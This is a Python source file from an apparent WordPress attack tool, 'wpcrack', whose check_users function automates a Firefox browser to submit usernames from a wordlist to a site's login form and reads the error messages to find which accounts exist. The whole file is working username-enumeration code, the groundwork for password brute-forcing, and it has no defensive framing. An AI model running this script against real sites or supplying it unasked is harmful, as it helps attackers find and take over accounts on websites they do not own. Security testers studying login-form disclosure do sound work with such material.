import sys
import time
from wpcrack.core.colors import *
from wpcrack.core.core import (
        update_url, 
        get_form_fields, 
        get_wordlist, 
        divide_line,
        get_mode,
        log_info
        )
from wpcrack.core.driver_firefox import driver_firefox
from wpcrack.triggers import (
        trigger_user_unknown, 
        trigger_user_known,
        trigger_incorrect_password
        )
from selenium.webdriver.common.by import By

def check_users(data:dict[str]):
    users_file = data["--users"]
    url = data["--url"]
    url = update_url(url=url)
    
    log_info(info=f"start wpcrack: {url}")
    
    form_fields = get_form_fields()
    login_field = form_fields["login"]
    password_field = form_fields["password"]
    submit_button = form_fields["submit"]
    login_error = form_fields["login_error"]
    default_password = "password"

    headless_mode = get_mode()
    driver = None

    users_list = get_wordlist(wordlist_file=users_file)
    if users_list == None:
        text_file_not_found = f"file not found {users_file}"
        sys.exit(f"| {RED}file not found: {BOLD}{users_file}{RESET}")
        log_info(info=text_file_not_found)
    if len(users_list) == 0:
        text_file_empty = f"file empty: {users_file}"
        sys.exit(f"| {RED}file empty: {BOLD}{users_file}{RESET}")
        log_info(info=text_file_empty)

    print(
            f"| {BOLD}url:              {GREEN}{url}{RESET}\n"
            f"| {BOLD}wordlist:         {GREEN}{users_file}{RESET}\n"
            f"| {BOLD}users:            {GREEN}{len(users_list)}{RESET}\n"
            f"| {BOLD}login field:      {GREEN}name={login_field}{RESET}\n"
            f"| {BOLD}password field:   {GREEN}name={password_field}{RESET}\n"
            f"| {BOLD}login error:      {GREEN}id={login_error}{RESET}\n"
            f"| {BOLD}submit:           {GREEN}name={submit_button}{RESET}\n"
            f"| {BOLD}headless mode:    {GREEN}{headless_mode}{RESET}\n"
            f"|{divide_line()[:-1]}"
            )

    if "wp_lang=en_US" not in url:
        url = f"{url}?wp_lang=en_US"
    try:
        driver = driver_firefox()
        
        for count_user, user in enumerate(users_list, start=1):
            print(
                    f"| [{RED}{count_user}{RESET}/{GREEN}{len(users_list)}{RESET}] "
                    f"{GREEN}check username: {user}{RESET}"
                    )
            driver.get(url)
            
            login_input = driver.find_element(By.NAME, login_field)
            password_input = driver.find_element(By.NAME, password_field)
            submit_input = driver.find_element(By.NAME, submit_button)
            
            login_input.send_keys(user)
            password_input.send_keys(default_password)
            submit_input.click()

            error = driver.find_element(By.ID, login_error).text
            log_info(info=f"user: {user}, error: {error}")

            trigger = trigger_user_unknown.replace("[USER]", user)
            if trigger in error:
                print(
                        f"| {RED}The form does not disclose "
                        f"the presence of a user on the site{RESET}\n"
                        f"| Trigger: {RED}{BOLD}{trigger}{RESET}"
                        )
                break
            trigger = trigger_user_known.replace("[USER]", user)
            if trigger in error:
                print(
                        f"| {RED}User {BOLD}{user}{RESET} {RED}"
                        f"is not registered on this site{RESET}"
                        )
            trigger = trigger_incorrect_password.replace(
                    "[USER]", user
                    )
            if trigger in error:
                print(
                        f"| {GREEN}USER FOUND: {BOLD}{user}{RESET}"
                        )
    
        if driver:
            driver.quit()

    except KeyboardInterrupt:
        sys.exit(f"\n{RED}Exit...{RESET}")
    except Exception as err:
        if driver:
            driver.quit()
        log_info(info=err)
        sys.exit(f"| {RED}Error: {BOLD}{err}{RESET}")

